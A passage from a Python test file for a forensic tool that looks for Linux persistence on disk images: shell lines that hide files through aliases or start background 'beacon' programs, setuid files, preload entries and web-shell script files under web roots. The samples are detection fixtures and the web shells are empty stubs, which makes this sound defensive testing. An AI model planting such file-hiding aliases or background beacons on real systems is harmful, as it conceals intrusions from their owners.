    passed. The last are now an explicit list of stock option words."""
    def said(line):
        return [meaning for test, meaning in linuxpersist.SHELL_NOTABLE if test.search(line)]

    assert said("echo $'it\\'s' & beacon")[0].startswith("starts a program in the background")
    assert said("echo \\&& /tmp/beacon")[0].startswith("starts a program in the background")
    assert said("alias ls='ls -I secret'")[0].startswith("replaces a common command")
    assert said("alias df='df -x tmpfs'")[0].startswith("replaces a common command")
    assert said('echo "$(/tmp/beacon &)"')[0].startswith("starts a program in the background")
    assert said('echo "`/tmp/beacon &`"')[0].startswith("starts a program in the background")
    assert said('echo "$(date) & more"') == []          # the & is in the quoted text, after the substitution
    for quiet in ("alias ls='ls -alF'", "alias ls='ls --color=auto'", "alias df='df -h'", "echo $'a\\tb'",
                  "a && b"):
        assert said(quiet) == [], quiet


def test_setuid_files_are_looked_for_only_where_modes_are_posix(tmp_path):
    """The engineering review's D-426 (2026-12-15): _setuid filtered on attributes & 3072 whatever the file system, so
    on an NTFS volume with a Linux tree at its root, compressed (0x800) and reparse (0x400) files were listed as
    setuid and setgid. It looks only where the index keeps POSIX modes, and says when it does not."""
    ix = Index(tmp_path / "i")
    ix._reset()
    blank = (None,) * 7
    ix._insert([("/", None, "", "dir", 0, 1, 0), ("/tmp", "/", "tmp", "dir", 0, 2, 0),
                ("/tmp/runme", "/tmp", "runme", "file", 10, 3, 0, *blank, None, 0o104755)])
    ix._finish({})
    for fs_type, listed in (("ext", True), ("ntfs", False)):
        reader = linuxpersist.Reader(types.SimpleNamespace(fs_type=fs_type), None, ix)
        linuxpersist._setuid(reader)
        found = [r for r in reader.rows if r is not None]
        assert bool(found) == listed, (fs_type, found)
        assert any("keeps no POSIX modes" in n for n in reader.notes) == (not listed)



def test_rows_carry_the_inode_change_time_and_the_note_points_to_accounts(tmp_path, monkeypatch):
    """The MCP server's round r1217 (Linux): persistence gave no ctime, the time a copy or touch does not set as it
    sets modified, and said nothing of persistence through accounts (a sudo user added, a shell changed from
    nologin), which `accounts` reads. Rows have `changed`, beside modified; the note points to `accounts`."""
    ix = _volume(tmp_path, monkeypatch)
    ix.db.execute("UPDATE entries SET ctime = ? WHERE path = '/etc/ld.so.preload'", (1_700_000_000 * 10**9,))
    ix.db.commit()
    session = types.SimpleNamespace(index=ix, case_insensitive=False, disk=None,
                                    volume=types.SimpleNamespace(fs_type="ext", label="0"))
    result = ops.run_persistence(session, types.SimpleNamespace(all=False), lambda m: None)
    rows = list(result.rows)
    preload = next(r for r in rows if r["path"].startswith("/etc/ld.so.preload"))
    assert preload["changed"] == "2023-11-14T22:13:20Z", preload
    assert ops.PERSISTENCE_COLUMNS.index("changed") == ops.PERSISTENCE_COLUMNS.index("modified") + 1
    assert any("`accounts` reads it" in n for n in result.notes)


def test_scripts_under_the_web_roots_are_listed_the_most_recently_changed_first(tmp_path, monkeypatch):
    """The MCP server's round r1220: a root-owned PHP web shell under the DocumentRoot was not flagged. Script files
    under the usual web roots and each DocumentRoot (Apache) or root (nginx) the configuration names are listed, the
    most recently changed first (the inode's change time), capped per root, with the count of all of them. The commit
    review: a config in sites-enabled is a link (Debian's are), a root can be a link, a script extension counts
    anywhere in the name, and .htaccess and .user.ini are always listed."""
    monkeypatch.setitem(CONTENTS, "/etc/apache2/sites-available/site.conf",
                        b"<VirtualHost *:80>\n  DocumentRoot \"/srv/linked\"\n</VirtualHost>\n")
    monkeypatch.setitem(LINKS, "/etc/apache2/sites-enabled/site.conf", "../sites-available/site.conf")
    monkeypatch.setitem(LINKS, "/srv/linked", "/srv/site")         # a linked root: followed to its folder
    for path in ("/var/www/html/index.php", "/var/www/html/readme.txt", "/var/www/html/shell.php.jpg",
                 "/var/www/html/.htaccess", "/srv/site/shell.phtml", "/srv/site/old.php", "/srv/site/new.pht",
                 "/srv/other/not-a-root.php"):
        monkeypatch.setitem(CONTENTS, path, b"<?php ?>")
    ix = _volume(tmp_path, monkeypatch)
    for path, ctime in (("/srv/site/shell.phtml", 9), ("/srv/site/new.pht", 8), ("/srv/site/old.php", 1),
                        ("/var/www/html/shell.php.jpg", 7), ("/var/www/html/.htaccess", 6),
                        ("/var/www/html/index.php", 2)):
        ix.db.execute("UPDATE entries SET ctime = ? WHERE path = ?", (WHEN + ctime * 10**9, path))
    monkeypatch.setattr(linuxpersist, "MAX_WEB_SCRIPTS", 2)
    rows, notes, _ = linuxpersist.find(None, None, ix)
    web = {r["path"]: r for r in rows if r["kind"] == "web script"}
    # per root, so a busy root does not push another out; old.php and index.php past the cap of 2, counted
    assert sorted(web) == ["/srv/site/new.pht", "/srv/site/shell.phtml", "/var/www/html/.htaccess",
                           "/var/www/html/shell.php.jpg"]
    # newest change first over all the roots (round r1225: the one script changed since the install came after 25 old
    # ones of a root earlier by path)
    assert list(web) == ["/srv/site/shell.phtml", "/srv/site/new.pht", "/var/www/html/shell.php.jpg",
                         "/var/www/html/.htaccess"]
    assert "under the web root /srv/site (named /srv/linked)" in web["/srv/site/shell.phtml"]["note"]
    assert "3 such file(s) there; the 2 most recently changed" in web["/srv/site/shell.phtml"]["note"]
    assert web["/var/www/html/.htaccess"]["note"].startswith("it changes what the web server runs")
    assert "3 such file(s)" in web["/var/www/html/shell.php.jpg"]["note"]     # readme.txt not one of them
    assert not any("web roots' scripts: not read" in n for n in notes)


def test_web_roots_past_the_cap_are_said(tmp_path, monkeypatch):
    """The commit reviews: roots past the cap were dropped silently, a named root that is not a folder took a place
    under the cap, and so could a folder with no scripts. Each is checked and counted first; those past the cap with
    scripts are all named in a note, with their counts."""
    monkeypatch.setitem(CONTENTS, "/etc/nginx/conf.d/a.conf",
                        b"root /nowhere;\nroot /srv/empty1;\nroot /srv/empty2;\nroot /srv/a;\nroot /srv/b;\n"
                        b"root /srv/c;\n")
    for path in ("/srv/a/x.php", "/srv/b/x.php", "/srv/c/x.php", "/srv/c/y.php", "/srv/empty1/a.txt",
                 "/srv/empty2/b.txt"):
        monkeypatch.setitem(CONTENTS, path, b"<?php ?>")
    ix = _volume(tmp_path, monkeypatch)
    monkeypatch.setattr(linuxpersist, "MAX_WEB_ROOTS", 2)
    monkeypatch.setattr(linuxpersist, "WEB_ROOTS", ())
    rows, notes, _ = linuxpersist.find(None, None, ix)
    assert sorted(r["path"] for r in rows if r["kind"] == "web script") == ["/srv/a/x.php", "/srv/b/x.php"]
    assert "web roots: 3 hold scripts; the first 2 by path are listed, not /srv/c (2)" in notes, notes


def test_linked_config_folders_and_linked_subfolders_are_followed(tmp_path, monkeypatch):
    """The second commit review: a sites-enabled that is itself a link to a folder was read as empty, and a link under
    a web root to a folder elsewhere (which the server follows) was not searched."""
    monkeypatch.setitem(CONTENTS, "/opt/sites/site.conf", b"DocumentRoot /srv/site\n")
    monkeypatch.setitem(LINKS, "/etc/apache2/sites-enabled", "/opt/sites")
    monkeypatch.setitem(CONTENTS, "/srv/site/index.php", b"<?php ?>")
    monkeypatch.setitem(CONTENTS, "/opt/hidden/shell.php", b"<?php ?>")
    monkeypatch.setitem(LINKS, "/srv/site/uploads", "/opt/hidden")
    ix = _volume(tmp_path, monkeypatch)
    monkeypatch.setattr(linuxpersist, "WEB_ROOTS", ())
    rows, notes, _ = linuxpersist.find(None, None, ix)
    web = {r["path"]: r for r in rows if r["kind"] == "web script"}
    assert sorted(web) == ["/opt/hidden/shell.php", "/srv/site/index.php"], (sorted(web), notes)
    assert "(named /srv/site/uploads, a link under a web root)" in web["/opt/hidden/shell.php"]["note"]


def test_a_link_to_a_parent_folder_does_not_fold_a_root_into_it(tmp_path, monkeypatch):
    """The third commit review: a link under a root to a folder holding a root (/var) merged the configured root into
    one listing, where its scripts competed with every other file; non-folders and repeats took places under the cap
    of named roots; and one root's links used up a budget shared with the others."""
    monkeypatch.setitem(LINKS, "/var/www/html/up", "/var")                 # an ancestor of /var/www: not taken
    monkeypatch.setitem(CONTENTS, "/var/www/html/shell.php", b"<?php ?>")
    monkeypatch.setitem(CONTENTS, "/var/lib/other.php", b"<?php ?>")
    monkeypatch.setitem(CONTENTS, "/etc/nginx/conf.d/a.conf",
                        b"root /nowhere1;\nroot /nowhere2;\nroot /var/www;\nroot /srv/b;\n")
    monkeypatch.setitem(CONTENTS, "/srv/b/x.php", b"<?php ?>")
    ix = _volume(tmp_path, monkeypatch)
    monkeypatch.setattr(linuxpersist, "WEB_ROOTS", ())
    monkeypatch.setattr(linuxpersist, "MAX_WEB_NAMED", 2)    # /nowhere1, /nowhere2 and the repeat take no place
    rows, notes, _ = linuxpersist.find(None, None, ix)
    web = {r["path"]: r for r in rows if r["kind"] == "web script"}
    # the link is listed, with where it leads, not dropped (the fourth commit review); /var is not searched
    assert sorted(web) == ["/srv/b/x.php", "/var/www/html/shell.php", "/var/www/html/up"], (sorted(web), notes)
    assert "under the web root /var/www," in web["/var/www/html/shell.php"]["note"]
    assert web["/var/www/html/up"]["note"].startswith("a link under a web root to /var, a folder that holds a web root")
    assert not any("folders named; not looked at" in n for n in notes)


def test_a_full_window_of_links_is_said(tmp_path, monkeypatch):
    """The fourth commit review: when a root's window of links looked at filled, the links past it were dropped with no
    word."""
    for n in range(3):
        monkeypatch.setitem(LINKS, f"/var/www/l{n}", "/nowhere")
    monkeypatch.setitem(CONTENTS, "/var/www/x.php", b"<?php ?>")
    ix = _volume(tmp_path, monkeypatch)
    monkeypatch.setattr(linuxpersist, "MAX_WEB_LINKS_SEEN", 2)
    _, notes, _ = linuxpersist.find(None, None, ix)
    assert any(n.startswith("web roots: more than 2 links under /var/www, the first by path looked at") for n in notes), \
        notes
